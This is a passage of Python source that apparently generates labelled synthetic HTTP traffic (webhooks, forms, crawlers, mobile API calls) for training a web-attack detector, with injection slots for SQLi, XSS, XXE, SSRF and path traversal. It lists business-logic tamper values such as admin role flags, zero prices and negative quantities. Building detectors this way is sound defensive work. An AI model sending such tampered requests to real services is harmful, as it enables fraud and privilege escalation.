    _with_body(headers, ctype, body)
    return {"method": "POST", "target": target, "headers": headers, "body": body}


def crawler(rng: random.Random, inj: Injection | None) -> dict:
    """Search and link-preview crawlers (and, for attacks, scanners that pretend to be one)."""
    host = rng.choice(synthetic._HOSTS)
    path = rng.choice([*(p(rng) for p in _PAGES), "/robots.txt", "/sitemap.xml"])
    target, where = _get_target(rng, path, _benign_pairs(rng, 0.5), inj)
    accept = rng.choice(
        [*synthetic._PAGE_ACCEPT, "*/*", "text/html", None, "application/json", "application/json"]
    )
    headers = _tool(rng, host, rng.choice(CRAWLERS), accept=accept)
    if accept is not None and rng.random() < 0.4:
        headers.append(["accept-language", rng.choice(["en-US,en;q=0.5", "en"])])
    if where == "header" and inj is not None:
        _inject_header(rng, headers, inj)
    return {"method": "GET", "target": target, "headers": headers, "body": ""}


def health(rng: random.Random, inj: Injection | None) -> dict:
    """Load-balancer and orchestrator health checks, and metrics scrapes. Always normal."""
    host = rng.choice(synthetic._HOSTS)
    path = rng.choice(
        [
            "/healthz",
            "/readyz",
            "/livez",
            "/health",
            "/status",
            "/ping",
            "/metrics",
            "/actuator/health",
            "/api/health",
        ]
    )
    ua = rng.choice(HEALTH_CHECKERS)
    if path == "/metrics":
        accept = (
            "application/openmetrics-text;version=1.0.0,text/plain;version=0.0.4;q=0.5,*/*;q=0.1"
        )
    else:
        accept = rng.choice([None, "*/*", "application/json", "text/plain"])
    method = "HEAD" if rng.random() < 0.15 else "GET"
    return {
        "method": method,
        "target": path,
        "headers": _tool(rng, host, ua, accept=accept),
        "body": "",
    }


def _event_id(rng: random.Random, prefix: str) -> str:
    return prefix + "".join(rng.choice(_ALNUM) for _ in range(24))


def webhook(rng: random.Random, inj: Injection | None) -> dict:
    """Webhooks from payment, code-hosting, shop and messaging services."""
    host = rng.choice(synthetic._HOSTS)
    name = rng.choice(synthetic._FIRST).title()
    text = inj.value if inj is not None else synthetic._benign_value(rng)
    kind = rng.randrange(5)
    if kind == 0:
        ua, target = "Stripe/1.0 (+https://stripe.com/docs/webhooks)", "/webhooks/stripe"
        obj = {
            "id": _event_id(rng, "in_"),
            "object": "invoice",
            "amount_paid": rng.randint(500, 90000),
            "currency": "aud",
            "customer_name": name,
            "description": text,
        }
        body = json.dumps(
            {"id": _event_id(rng, "evt_"), "type": "invoice.paid", "data": {"object": obj}}
        )
    elif kind == 1:
        ua, target = f"GitHub-Hookshot/{_hex(rng, 7)}", "/api/webhooks/github"
        body = json.dumps(
            {
                "action": rng.choice(["opened", "closed", "synchronize"]),
                "number": rng.randint(1, 4000),
                "pull_request": {"title": text, "user": {"login": name.lower()}},
                "repository": {"full_name": f"example/{_slug(rng)}"},
            }
        )
    elif kind == 2:
        ua, target = "Shopify-Captain-Hook", "/hooks/shopify/orders-create"
        body = json.dumps(
            {
                "id": rng.randint(10**9, 10**10),
                "email": f"{name.lower()}@example.com",
                "total_price": f"{rng.uniform(5, 500):.2f}",
                "note": text,
                "line_items": [
                    {"sku": f"SKU-{rng.randint(100, 999)}", "quantity": rng.randint(1, 3)}
                ],
            }
        )
    elif kind == 3:
        ua, target = "PayPal/AUHD-214.0-58842212", "/callbacks/paypal"
        body = json.dumps(
            {
                "id": _event_id(rng, "WH-"),
                "event_type": "PAYMENT.CAPTURE.COMPLETED",
                "resource": {"amount": {"value": f"{rng.uniform(5, 500):.2f}"}, "custom_id": text},
            }
        )
    else:
        ua, target = "TwilioProxy/1.1", "/api/twilio/sms"
        fields = {
            "MessageSid": _event_id(rng, "SM"),
            "From": "+614" + str(rng.randint(10**7, 10**8 - 1)),
            "Body": text,
        }
        body = urllib.parse.urlencode(fields)
        headers = _tool(rng, host, ua, accept="*/*")
        _with_body(headers, "application/x-www-form-urlencoded", body)
        return {"method": "POST", "target": target, "headers": headers, "body": body}
    headers = _tool(rng, host, ua, accept=rng.choice(["*/*", None, "application/json"]))
    _with_body(headers, "application/json", body)
    return {"method": "POST", "target": target, "headers": headers, "body": body}


def mobile(rng: random.Random, inj: Injection | None) -> dict:
    """A shop's mobile app calling its API."""
    host = rng.choice(synthetic._HOSTS)
    headers = _tool(rng, host, _app_ua(rng), accept="application/json", bearer=0.7)
    if rng.random() < 0.6:
        headers.append(["accept-language", rng.choice(synthetic._LANGUAGES)])
    if rng.random() < 0.55 and not (inj is not None and inj.tamper):
        pairs = rng.choice(
            [
                [("category", rng.choice(synthetic._WORDS)), ("page", str(rng.randint(1, 20)))],
                [("q", synthetic._benign_value(rng))],
                [],
                [("lat", f"{rng.uniform(-38, -27):.4f}"), ("lng", f"{rng.uniform(115, 153):.4f}")],
            ]
        )
        path = rng.choice(
            ["/api/v1/products", "/api/v1/stores/nearby", "/api/v1/cart", "/api/v1/me"]
        )
        target, where = _get_target(rng, path, pairs, inj)
        if where == "header" and inj is not None:
            _inject_header(rng, headers, inj)
        return {"method": "GET", "target": target, "headers": headers, "body": ""}
    method = rng.choice(["POST", "POST", "PUT"])
    obj = {"product_id": rng.randint(1, 9999), "qty": rng.randint(1, 4), "device": _uuid(rng)}
    if rng.random() < 0.4:
        obj["note"] = synthetic._benign_value(rng)
    if inj is not None and inj.tamper:
        obj.update(inj.tamper)
    elif inj is not None:
        obj[rng.choice(["note", "coupon", "address", "url"])] = inj.value
    body = json.dumps(obj)
    _with_body(headers, "application/json; charset=utf-8", body)
    target = rng.choice(["/api/v1/cart/items", "/api/v1/orders", "/api/v1/wishlist"])
    return {"method": method, "target": target, "headers": headers, "body": body}


# Forms a browser posts (paths the fresh browser test does not use).
_FORMS: list[tuple[str, Callable[[random.Random], list[tuple[str, str]]]]] = [
    (
        "/contact-us",
        lambda r: [
            ("name", r.choice(synthetic._FIRST).title()),
            ("email", f"{r.choice(synthetic._FIRST)}{r.randint(1, 99)}@example.com"),
            ("message", synthetic._benign_value(r)),
        ],
    ),
    (
        "/newsletter/subscribe",
        lambda r: [
            ("email", f"{r.choice(synthetic._FIRST)}@example.org"),
            ("list", r.choice(["weekly", "offers"])),
        ],
    ),
    (
        "/comments/new",
        lambda r: [
            ("post_id", str(r.randint(1, 900))),
            ("author", r.choice(synthetic._FIRST).title()),
            ("comment", synthetic._benign_value(r)),
        ],
    ),
    (
        "/reviews/new",
        lambda r: [
            ("product", str(r.randint(1, 9999))),
            ("rating", str(r.randint(1, 5))),
            ("title", synthetic._benign_value(r)),
            ("body", synthetic._shopper_phrase(r)),
        ],
    ),
    (
        "/support/request",
        lambda r: [
            ("order", str(r.randint(10000, 99999))),
            ("topic", r.choice(["delivery", "returns", "billing"])),
            ("details", synthetic._benign_value(r)),
        ],
    ),
    (
        "/quote/request",
        lambda r: [
            ("company", _slug(r).title()),
            ("units", str(r.randint(1, 500))),
            ("notes", synthetic._benign_value(r)),
        ],
    ),
    (
        "/events/rsvp",
        lambda r: [("event", str(r.randint(1, 80))), ("guests", str(r.randint(0, 3)))],
    ),
    (
        "/store-locator/search",
        lambda r: [
            ("postcode", str(r.randint(2000, 7999))),
            ("radius", r.choice(["5", "10", "25"])),
        ],
    ),
]
_FORM_TEXT = ("message", "comment", "title", "body", "details", "notes", "author", "company")
RICH_TEXT_SHARE = 0.35  # form posts and JSON writes with a rich-text field (ADR 0038)


def form(rng: random.Random, inj: Injection | None) -> dict:
    """Form posts from a browser (or a script with a browser's user agent): contact, newsletter,
    comment, review and support forms."""
    host = rng.choice(synthetic._HOSTS)
    path, make = rng.choice(_FORMS)
    fields = make(rng)
    if rng.random() < 0.3:
        fields.append(("csrf_token", _hex(rng, 32)))
    raw = None
    if inj is not None:
        names = [k for k, _ in fields if k in _FORM_TEXT] or [fields[0][0]]
        raw = rng.choice(names)
        fields = [(k, inj.value if k == raw else v) for k, v in fields]
    if rng.random() < RICH_TEXT_SHARE:
        # A field posted from a rich-text editor (ADR 0038), the same way for both labels; with
        # an attack it is never the attacked field.
        rich = "description" if raw != "description" else "notes"
        if rich in dict(fields):
            fields = [(k, synthetic.rich_text(rng) if k == rich else v) for k, v in fields]
        else:
            fields.append((rich, synthetic.rich_text(rng)))
    body = _query(fields, raw=raw)
    r = rng.random()
    accept = rng.choice(synthetic._PAGE_ACCEPT) if r < 0.7 else "*/*" if r < 0.85 else None
    headers = _browser(
        rng,
        host,
        accept=accept,
        cookie=0.45,
        referer=f"{_own(host)}{path.rsplit('/', 1)[0] or '/'}",
        origin=_own(host) if rng.random() < 0.85 else None,
    )
    ctype = "application/x-www-form-urlencoded"
    _with_body(headers, ctype if rng.random() < 0.9 else f"{ctype}; charset=UTF-8", body)
    return {"method": "POST", "target": path, "headers": headers, "body": body}


def beacon(rng: random.Random, inj: Injection | None) -> dict:
    """Analytics and monitoring beacons (``navigator.sendBeacon``): a POST whose data is mostly
    in the query string, with a text/plain body that is often empty."""
    host = rng.choice(synthetic._HOSTS)
    path = rng.choice(
        [
            "/g/collect",
            "/collect",
            "/j/collect",
            "/beacon",
            "/rum",
            "/analytics/events",
            "/i/v1/track",
        ]
    )
    page = rng.choice(_PAGES)(rng)
    pairs = [
        ("v", "2"),
        (
            "tid",
            "G-" + "".join(rng.choice(string.ascii_uppercase + string.digits) for _ in range(10)),
        ),
        ("cid", f"{rng.randint(10**8, 10**9)}.{rng.randint(10**8, 10**9)}"),
        ("en", rng.choice(["page_view", "scroll", "click", "view_item", "add_to_cart"])),
        ("dl", f"{_own(host)}{page}"),
    ]
    if rng.random() < 0.5:
        pairs.append(("dt", synthetic._benign_value(rng)))
    target, where = _get_target(rng, path, pairs, inj)
    body = ""
    if rng.random() < 0.4:
        body = rng.choice(
            [
                json.dumps({"t": "pv", "ts": rng.randint(10**12, 2 * 10**12)}),
                f"en=scroll&epn.percent_scrolled={rng.choice([25, 50, 90])}",
                json.dumps({"lcp": rng.randint(300, 4000), "cls": round(rng.random() / 4, 3)}),
            ]
        )
    headers = _browser(
        rng,
        host,
        accept="*/*",
        cookie=0.5,
        referer=f"{_own(host)}{page}",
        origin=_own(host) if rng.random() < 0.5 else None,
    )
    if where == "header" and inj is not None:
        _inject_header(rng, headers, inj)
    _with_body(headers, rng.choice(["text/plain;charset=UTF-8", "text/plain"]), body)
    return {"method": "POST", "target": target, "headers": headers, "body": body}


# Front controllers that take everything as parameters (``/?p=12``, ``/index.php?page=about``):
# m15 had about 160 attacks and 1,400 normal rows there, and missed attacks on them (ADR 0037).
_ROOTS = ["/", "/", "/", "/index.php", "/index.jsp", "/default.aspx", "/index.html", "/home"]
_ROOT_VALUES: dict[str, Callable[[random.Random], str]] = {
    "p": lambda r: r.choice([str(r.randint(1, 9999)), _slug(r), r.choice(synthetic._WORDS)]),
    "q": synthetic._benign_value,
    "s": synthetic._benign_value,
    "page": lambda r: r.choice([str(r.randint(1, 40)), "about", "contact", "faq", _slug(r)]),
    "id": lambda r: r.choice([str(r.randint(1, 99999)), _uuid(r)]),
    "lang": lambda r: r.choice(["en", "de", "fr", "ja", "en-AU", "pt-BR"]),
    "view": lambda r: r.choice(["list", "grid", "detail", "print", "compact"]),
    "cat": lambda r: r.choice(synthetic._WORDS),
    "action": lambda r: r.choice(["view", "list", "search", "subscribe", "add", "cart", "logout"]),
    "mode": lambda r: r.choice(["light", "dark", "edit", "preview", "full"]),
    "file": lambda r: f"{_slug(r)}.{r.choice(['pdf', 'csv', 'txt', 'html'])}",
    "tab": lambda r: r.choice(["overview", "reviews", "specs", "shipping", "faq"]),
}


def root(rng: random.Random, inj: Injection | None) -> dict:
    """The site root or a front controller with generic parameters (``p``, ``q``, ``page``,
    ``id``, ``view``...): a GET with a query or a form POST, from a browser or a tool. A payload
    replaces one parameter's value."""
    host = rng.choice(synthetic._HOSTS)
    path = rng.choice(_ROOTS)
    names = rng.sample(list(_ROOT_VALUES), rng.choice([1, 1, 2, 2, 3]))
    pairs = [(k, _ROOT_VALUES[k](rng)) for k in names]
    raw = None
    post = rng.random() < 0.35
    if inj is not None:
        raw = rng.choice(names)
        pairs = [(k, inj.value if k == raw else v) for k, v in pairs]
        inj.where = "body" if post else "query"
    if rng.random() < 0.3:
        headers = _tool(rng, host, rng.choice(TOOLS), accept=rng.choice(["*/*", None]))
    else:
        accept = rng.choice(synthetic._PAGE_ACCEPT)
        headers = _browser(rng, host, accept=accept, cookie=0.5, referer=_referer(rng, host))
    if post:
        body = _query(pairs, raw=raw)
        ctype = "application/x-www-form-urlencoded"
        _with_body(headers, ctype if rng.random() < 0.9 else f"{ctype}; charset=UTF-8", body)
        return {"method": "POST", "target": path, "headers": headers, "body": body}
    return {
        "method": "GET",
        "target": f"{path}?{_query(pairs, raw=raw)}",
        "headers": headers,
        "body": "",
    }


@dataclass(frozen=True)
class Kind:
    weight: int
    build: Callable[[random.Random, Injection | None], dict]
    attacks: tuple[str, ...]


KINDS: dict[str, Kind] = {
    "page": Kind(14, page, PAYLOAD_CATEGORIES),
    "static": Kind(7, static, ("path_traversal",)),
    "head": Kind(7, head, ("path_traversal", "sqli")),
    "options": Kind(7, options, ("sqli", "xss", "path_traversal")),
    "api_write": Kind(12, api_write, (*PAYLOAD_CATEGORIES, "business_logic")),
    "api_read": Kind(11, api_read, PAYLOAD_CATEGORIES),
    "xml": Kind(9, xml, ("sqli", "xss", "xxe")),
    "upload": Kind(6, upload, ("path_traversal", "xss", "sqli")),
    "crawler": Kind(8, crawler, ("sqli", "xss", "path_traversal")),
    "health": Kind(5, health, ()),
    "webhook": Kind(6, webhook, ("sqli", "xss", "ssrf")),
    "mobile": Kind(10, mobile, ("sqli", "xss", "ssrf", "business_logic")),
    "form": Kind(12, form, PAYLOAD_CATEGORIES),
    "beacon": Kind(5, beacon, ("xss", "sqli")),
    "root": Kind(12, root, PAYLOAD_CATEGORIES),
}

_TAMPERS: list[Callable[[random.Random], dict]] = [
    lambda r: {"role": "admin"},
    lambda r: {"is_admin": True},
    lambda r: {"price": 0.01},
    lambda r: {"qty": -r.randint(1, 20)},
    lambda r: {"discount": 100},
    lambda r: {"total": -1},
    lambda r: {"user_id": r.randint(1, 50)},
]


def _injection(rng: random.Random, category: str, split: str, kind: str) -> Injection:
    if category == "business_logic":
        return Injection("business_logic", 3, tamper=rng.choice(_TAMPERS)(rng))
    if category == "xxe":
        want_odd = split == "test"
        idx = rng.choice([i for i in range(len(_XXE)) if (i % 2 == 1) == want_odd])
        doctype, cat, severity = _XXE[idx]
        return Injection(cat, severity, doctype=doctype, idx=idx, pool="xxe")
    if kind == "head" and category == "path_traversal" and rng.random() < 0.6:
        want_odd = split == "test"
        idx = rng.choice([i for i in range(len(PROBES)) if (i % 2 == 1) == want_odd])
        return Injection("path_traversal", 3, idx=idx, pool="probe")  # a path, no payload
    value, severity, idx = synthetic.pick_payload(rng, category, split)
    return Injection(category, severity, value=value, idx=idx)


_ID = re.compile(r"/(?:\d+|[0-9a-f]{8}-[0-9a-f-]{27}|[0-9a-f]{24})(?=/|$)")
_SENSITIVE = ("/account", "/api/profile", "/api/settings", "/api/v1/users", "/graphql")


def _route(rng: random.Random, req: dict, inj: Injection | None) -> None:
    """Half the rows match a configured route (its template), as on a site with routes set. A
    payload in the path matches no configured route."""
    if rng.random() < 0.5 and (inj is None or inj.where != "path"):
        path = req["target"].split("?", 1)[0]
        req["route"] = _ID.sub("/{id}", path)
        if path.startswith(_SENSITIVE):
            req["sensitive"] = True


def generate(
    n: int, *, split: str, seed: int, attack_fraction: float = ATTACK_FRACTION
) -> Iterator[Row]:
    """``n`` rows for ``split`` ("train" or "test"), like ``synthetic.generate``."""
    rng = random.Random(f"{seed}:{split}:clients")  # noqa: S311 (generation, not security)
    names = list(KINDS)
    weights = [KINDS[k].weight for k in names]
    for _ in range(n):
        name = rng.choices(names, weights)[0]
        kind = KINDS[name]
        inj = None
        if kind.attacks and rng.random() < attack_fraction:
            category = rng.choice(kind.attacks)
            inj = _injection(rng, category, split, name)
            req = kind.build(rng, inj)
            meta = {"kind": name, "split": split, "where": inj.where}
            if inj.idx is not None:
                meta[f"{inj.pool}_idx"] = inj.idx
            row = Row(req, 1, inj.category, inj.severity, source="clients", meta=meta)
            crs = synthetic._crs_for(rng, inj.category, evasive_rate=0.5)
        else:
            row = Row(kind.build(rng, None), 0, "none", 1, source="clients", meta={"kind": name})
            crs = None
            if rng.random() < 0.06:
                crs = {
                    "score": rng.choice([2, 3, 5]),
                    "rules": [rng.choice([920350, 942100, 941100])],
                }
        row.request["rate"] = synthetic._ordinary_rate(rng)
        if crs:
            row.request["crs"] = crs
        _route(rng, row.request, inj)
        yield row
